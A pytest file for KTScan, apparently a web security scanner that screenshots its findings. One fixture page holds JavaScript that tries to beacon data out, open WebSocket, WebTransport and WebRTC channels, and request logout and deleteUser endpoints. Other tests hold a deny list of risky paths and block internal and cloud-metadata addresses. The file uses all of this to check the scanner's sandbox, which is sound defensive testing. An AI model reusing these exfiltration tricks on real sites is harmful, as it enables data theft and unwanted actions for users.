import http.server
import re
import socket
import ssl
import subprocess
import threading
import time

import pytest
from PySide6.QtGui import QImage
from PySide6.QtWidgets import QApplication

from ktscan import devtools, screenshots
from ktscan.checks import CHECKS, Context, crawl
from ktscan.issues import make
from ktscan.net import Client, OutOfScope, Session, Stopped, parse_target
from test_core import STRIPE, Portal, Weak, serve  # noqa: F401


cookies = dict(CHECKS)["Cookies"]


@pytest.fixture(autouse=True)
def app():
    return QApplication.instance() or QApplication([])


@pytest.fixture
def shown(monkeypatch):
    """What each image shows: (address, framed text, whether it is the source) or the marked header rows."""
    shots, camera = [], screenshots._Camera
    window, headers, row = camera._window, camera._headers, camera._row

    def record_window(self, url, find="", source=False, frame_headers=None, **kwargs):
        def record_choice(received):
            chosen = frame_headers(received)
            listed[:] = [(name, value, "found" if n in (chosen or []) else "") for n, (name, value) in enumerate(received)]
            return chosen
        listed = []
        image = window(self, url, find, source, frame_headers=frame_headers and record_choice, **kwargs)
        if image:
            shots.append(listed if frame_headers else (url, find, source))
        return image

    def record_headers(self, *args, **kwargs):
        rows.clear()
        before = len(shots)
        image = headers(self, *args, **kwargs)
        if len(shots) == before:  # DevTools did not show them
            shots.append([r for r in rows])
        return image

    def record_row(self, name, value, mark=""):
        rows.append((name, value, mark))
        return row(self, name, value, mark)
    rows = []
    monkeypatch.setattr(camera, "_window", record_window)
    monkeypatch.setattr(camera, "_headers", record_headers)
    monkeypatch.setattr(camera, "_row", record_row)
    return shots


@pytest.fixture
def certificate(tmp_path):
    subprocess.run(["openssl", "req", "-x509", "-newkey", "rsa:2048", "-nodes", "-days", "2", "-subj", "/CN=x",
                    "-keyout", tmp_path / "k", "-out", tmp_path / "c"], check=True, capture_output=True)
    context = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
    context.load_cert_chain(tmp_path / "c", tmp_path / "k")
    return context


def red(image):
    """How many pixels have the colour of the frame."""
    picture = QImage.fromData(image)
    return sum(picture.pixelColor(x, y).name() == "#e00000"
               for x in range(0, picture.width(), 2) for y in range(0, picture.height(), 2))


def context(url, session=Session(), found=None):
    log = []
    ctx = Context(Client(parse_target(url), session, rate=1000), (found if found is not None else []).append,
                  log.append)
    ctx.messages = log
    return ctx


def test_images_prove_the_issues(serve, shown):
    found, images = [], {}
    ctx = context(serve(Weak), Session.parse("sid=mysessionsecret"), found)
    for _, check in CHECKS:
        check(ctx)
    site = ctx.target.url
    detected = [make("outdated", site, "jQuery 3.4.1 was detected.", "test"),
                make("eol", site, "PHP 5.6.1 was detected.", "test"),
                make("eol", site, "Nginx 9.9.9 was detected.", "test")]
    order = []
    screenshots.take(ctx, found + detected, lambda f, image: (order.append(f), images.update({id(f): image})))
    assert len(order) == len(shown) == len(found) + 2, ctx.messages
    assert "Nginx" not in repr(shown) and detected[2] not in order  # nothing shows it, so nothing is claimed
    assert all(image.startswith(b"\x89PNG") for image in images.values())
    assert "supersecretvalue" not in repr(shown) and "mysessionsecret" not in repr(shown)
    by_kind = {f.kind: shot for f, shot in zip(order, shown)}
    assert by_kind["exposed-env"] == (site + ".env", "", False)
    assert re.search(r"/[0-9a-f]{16}$", by_kind["error-trace"][0])
    assert by_kind["leaked-key"] == (site + "static/app.js", STRIPE, True)  # served as HTML
    assert by_kind["html-comment"] == (site, "TODO remove password", True)
    assert by_kind["outdated"] == (site + "static/app.js", "jQuery v3.4.1", False)
    assert red(images[id(detected[0])]) > 50 and not red(images[id(next(f for f in order if f.kind == "robots"))])
    assert ("X-Powered-By", "PHP/5.6.1", "found") in by_kind["eol"]
    assert by_kind["clickjacking"] == (site, "", False)
    assert "X-Frame-Options" not in {name for name, _, mark in by_kind["framing"] if not mark}
    names = [name for name, _, mark in by_kind["csp-missing"] if not mark]
    assert "Content-Type" in names and "Content-Security-Policy" not in names
    assert [r for r in by_kind["cookie-httponly"] if r[2]] == [("Set-Cookie", "sid=[value hidden]; Path=/", "found")]
    assert ("Origin", "https://origin-check.example", "") in by_kind["cors-credentials"]
    assert ("Access-Control-Allow-Credentials", "true", "found") in by_kind["cors-credentials"]


def test_cookie_is_shown_in_the_response_that_sets_it(serve, shown):
    found, images = [], []
    ctx = context(serve(Portal) + "one/two/", Session.parse("sid=mysessionsecret"), found)
    cookies(ctx)
    gone = make("cookie-httponly", ctx.target.url, "Set-Cookie: old=[value hidden]", "test", param="old")
    screenshots.take(ctx, [*found, gone], lambda f, image: images.append(f))
    assert images == found and len(found) == 5  # no picture of a cookie that the site does not set
    for finding, rows in zip(found, shown):
        (_, value, _), *absent = [row for row in rows if row[2]]  # only the table has a row for what is absent
        assert value.startswith(f"{finding.param}=[value hidden]")
        assert not absent or absent[0][0] == f"Cookie {finding.param}"
    assert "secret" not in repr(shown)


@pytest.mark.parametrize("secure", [False, True])
def test_clickjacking_is_shown_only_if_the_browser_really_frames_the_page(serve, certificate, secure):
    class Framed(Weak):
        def do_GET(self):
            self.send_response(200)
            self.send_header("Content-Type", "text/html")
            if self.path == "/refuses":
                self.send_header("X-Frame-Options", "DENY")
            if self.path == "/policy":
                self.send_header("Content-Security-Policy", "frame-ancestors 'self'")
            self.end_headers()
            script = {"/hides": "if (top !== self) document.documentElement.style.display = 'none'",
                      "/leaves": "if (top !== self) top.location = self.location"}.get(self.path, "")
            self.wfile.write(f"<body style='background:#00f'><script>{script}</script>mysessionsecret"[
                :None if self.path == "/echoes" else -15].encode())
    site = serve(Framed, certificate if secure else None)
    ctx, images = context(site, Session.parse("sid=mysessionsecret")), {}
    findings = [make("clickjacking", site + path, "x", "test")
                for path in ("open?a=<b>", "leaves", "refuses", "policy", "hides", "echoes")]
    screenshots.take(ctx, findings, lambda f, image: images.update({f.url.removeprefix(site): image}))
    assert set(images) - {"leaves"} == {"open?a=<b>"}, ctx.messages  # browsers may stop a page from leaving
    picture = QImage.fromData(images["open?a=<b>"])
    assert picture.pixelColor(640, 700).name() in ("#7f7fff", "#8080ff")  # blue, half transparent on white
    assert sum("inside a page of another site" in gap for gap in ctx.gaps) == 6 - len(images)


@pytest.mark.parametrize("status", [403, 200, 202])  # the last is the test of a firewall
def test_a_block_page_is_never_shown_as_proof(serve, shown, status):
    """A firewall can answer every address with its own page, which has none of the headers the site lacks either."""
    class Guarded(Weak):
        blocked = False

        def do_GET(self):
            if not self.blocked:
                return super().do_GET()
            self.send_response(status)
            self.send_header("Content-Type", "text/html")
            if status == 202:
                self.send_header("x-amzn-waf-action", "challenge")
            self.end_headers()
            self.wfile.write(b"<h1>Access denied</h1>Please confirm that you are a human visitor.")
    found = []
    ctx = context(serve(Guarded), found=found)
    for _, check in CHECKS:
        check(ctx)
    assert {"csp-missing", "clickjacking", "exposed-env", "banner", "cors-credentials"} <= {f.kind for f in found}
    found.append(make("found-path", ctx.target.url + "old", f"GET {ctx.target.url}old answered 500 with 9 bytes.", "test"))
    Guarded.blocked = True
    screenshots.take(ctx, found, lambda *shot: None)
    assert not shown, shown
    said = [gap for gap in ctx.gaps if "blocking KTScan" in gap]  # once, and only if the answer itself says so
    assert len(said) == (status != 200)
    assert all(f"answered {status}" in gap and f"{len(found)} issue(s)" in gap for gap in said)
    assert status == 200 or not any("No screenshot" in line for line in ctx.messages)


def test_a_site_that_always_refused_is_not_said_to_block(serve, shown):
    class Refusing(Weak):
        def send_response(self, *args):
            super().send_response(403)
    found = []
    ctx = context(serve(Refusing), found=found)
    dict(CHECKS)["Security headers"](ctx)
    screenshots.take(ctx, found[:1], lambda *shot: None)
    assert len(shown) == 1 and not ctx.gaps


def test_bad_certificate(serve, certificate, shown):
    url = serve(Weak, certificate)
    ctx, images = context(url), []
    findings = [make("cert-invalid", url, "self-signed", "test"), make("listing", url + "static/", "x", "test"),
                make("tls-old", url, "x", "test")]
    screenshots.take(ctx, findings, lambda f, image: images.append(image))
    assert len(images) == 2 and images[0] != images[1]
    assert "Outdated TLS" in ctx.messages[-1]


def test_headers_are_shown_in_devtools(serve, monkeypatch):
    site = serve(Weak)
    findings = [make("csp-missing", site, "x", "test"), make("cors-open", site, "Sent Origin: https://o.example", "test"),
                make("cookie-httponly", site, "Set-Cookie: sid=[value hidden]; Path=/", "test", param="sid")]
    ctx, sizes, given, show = context(site, Session.parse("sid=mysessionsecret")), [], [], devtools.DevTools.show

    def record(self, url, sent, received):
        given.append((sent, received))
        return show(self, url, sent, received)
    monkeypatch.setattr(devtools.DevTools, "show", record)

    def take():
        sizes.clear()

        def add(finding, image):
            picture = QImage.fromData(image)
            sizes.append((picture.width(), red(image) > 50))
            if picture.width() == devtools.WIDTH:
                assert picture.height() == devtools.HEIGHT  # the window and nothing below it
        screenshots.take(ctx, findings, add)
        return sizes
    assert take() == [(devtools.WIDTH, True), (1280, False), (devtools.WIDTH, True)], ctx.messages
    assert "mysessionsecret" not in repr(given) and "supersecretvalue" not in repr(given)
    assert ("Cookie", "[value hidden]") in given[0][0] and not ctx.messages
    monkeypatch.setattr(devtools, "OPEN", "throw new Error('changed');")  # as a new version of the browser may do
    assert [width for width, _ in take()] == [1280] * 3 and "headers as a table" in ctx.messages[0]


def test_devtools_that_opens_slowly_is_waited_for(serve, monkeypatch):
    ctx, sizes, run, asked = context(serve(Weak)), [], devtools.DevTools._run, []

    def slow(self, code, **values):
        asked.append(code)
        if len(asked) == 1:
            raise devtools.DevToolsError("No answer")  # the empty page was just replaced
        if len(asked) < 5:  # still empty, so there is nothing to load
            code = code.replace("location.protocol", "'about:'").replace("await load(", "await import('./' + ")
            assert "import(" not in code, "used before it had loaded"
        return run(self, code, **values)
    monkeypatch.setattr(devtools.DevTools, "_run", slow)
    screenshots.take(ctx, [make("csp-missing", ctx.target.url, "x", "test")],
                     lambda _, image: sizes.append(QImage.fromData(image).width()))
    assert sizes == [devtools.WIDTH] and not ctx.messages


@pytest.mark.parametrize("secure", [False, True])
@pytest.mark.parametrize("kind", ["found-path", "referrer-missing"])  # the second opens DevTools
def test_browser_loads_outside_content_but_cannot_go_around_the_app(serve, certificate, secure, kind):
    """A hostile page tries every way out. Only plain content may be fetched, without the login."""
    hits = []

    def listen(kind):
        sock = socket.socket(socket.AF_INET, kind)
        sock.bind(("127.0.0.2", 0))
        if kind == socket.SOCK_STREAM:
            sock.listen()

        def run():
            while True:
                try:
                    hits.append(sock.accept()[1] if kind == socket.SOCK_STREAM else sock.recv(99))
                except OSError:
                    return
        threading.Thread(target=run, daemon=True).start()
        return sock
    tcp, udp = listen(socket.SOCK_STREAM), listen(socket.SOCK_DGRAM)
    out = "http://127.0.0.2:%d" % tcp.getsockname()[1]
    ice = "127.0.0.2:%d" % udp.getsockname()[1]
    seen, outside = [], []

    class Outside(http.server.BaseHTTPRequestHandler):
        def do_GET(self):
            outside.append((self.command, self.path, self.headers["Cookie"], "ktscan" in self.headers["User-Agent"]))
            self.send_response(302 if self.path == "/moved" else 200)
            self.send_header("Location", "/image")
            self.end_headers()
        do_POST = do_GET

        def log_message(self, *args):
            pass
    cdn = serve(Outside).replace("127.0.0.1", "localhost")  # another host name, so not the target

    class Hostile(http.server.BaseHTTPRequestHandler):
        def do_GET(self):
            seen.append((self.command, self.path))
            if self.path.startswith("/poll"):
                return time.sleep(6)
            self.send_response(200)
            self.send_header("Content-Type", "text/html")
            self.end_headers()
            self.wfile.write(f"""<link rel=stylesheet href=/reset.css><link rel=preconnect href="{out}">
                <img src="{cdn}moved"><iframe src="{cdn}frame"></iframe><p>{'mysessionsecret' if kind == 'found-path' else ''}</p>
                <script>
                //# sourceMappingURL=/map
                </script><script>
                for (const go of [
                    () => fetch('/post', {{method: 'POST'}}), () => fetch('/logout'),
                    () => fetch('/userLogout'), () => fetch('/api/deleteUser?id=1'),
                    () => fetch('/poll?1').catch(() => fetch('/poll?2')),
                    () => navigator.sendBeacon('{cdn}beacon', 'x'), () => new WebSocket('ws' + '{out}'.slice(4)),
                    () => new WebSocket('ws://' + location.host + '/socket'), () => window.open('{out}/w'),
                    () => new WebTransport('https://{ice}/t'),
                    () => {{ const p = new RTCPeerConnection({{iceServers: [{{urls: 'stun:{ice}'}}]}});
                             p.createDataChannel('x'); p.createOffer().then(o => p.setLocalDescription(o)); }},
                ]) try {{ go() }} catch (e) {{}}
                </script>""".encode())
        do_POST = do_GET

        def log_message(self, *args):
            pass
    url = serve(Hostile, certificate if secure else None)
    ctx, images = context(url, Session.parse("sid=mysessionsecret")), []
    started = time.monotonic()
    screenshots.take(ctx, [make(kind, url, "x", "test")], lambda *shot: images.append(shot))
    assert time.monotonic() - started < 12  # one wait for the address that hangs, not two
    tcp.close(), udp.close()
    assert len(images) == 1, ctx.messages
    assert not hits
    assert set(outside) == {("GET", path, None, True) for path in ("/moved", "/image", "/frame")}
    assert set(seen) == {("GET", "/"), ("GET", "/reset.css"), ("GET", "/poll?1")}


def test_stop_and_missing_browser(serve, monkeypatch):
    ctx = context(serve(Weak))
    finding = make("no-https", ctx.target.url, "x", "test")
    ctx.client.stop.set()
    with pytest.raises(Stopped):
        screenshots.take(ctx, [finding], None)
    monkeypatch.setattr(screenshots, "BROWSERS", ())
    with pytest.raises(screenshots.ScreenshotError, match="Install KTScan again"):
        screenshots.take(ctx, [finding], None)


def test_a_page_cannot_make_the_browser_change_data():
    """The browser must refuse what the crawler refuses."""
    for path in ("logout", "userLogout", "api/deleteUser?id=1", "account/removeItem", "resetCart", "%64eleteUser"):
        assert crawl._risky(path) and screenshots._risky(f"https://a.example/{path}"), path
    for path in ("reset.css", "js/resetStyles.js?v=2", "api/items", "catalogout"):  # or pictures lose their styles
        assert not screenshots._risky(f"https://a.example/{path}"), path


def test_public_site_cannot_show_the_testers_network():
    camera = object.__new__(screenshots._Camera)
    camera.ctx, camera.outside = context("http://93.184.216.34/"), {}
    for url in ("http://127.0.0.1:1/", "http://10.0.0.1/", "http://localhost/", "http://169.254.169.254/"):
        with pytest.raises(OutOfScope):
            camera._fetch(url)
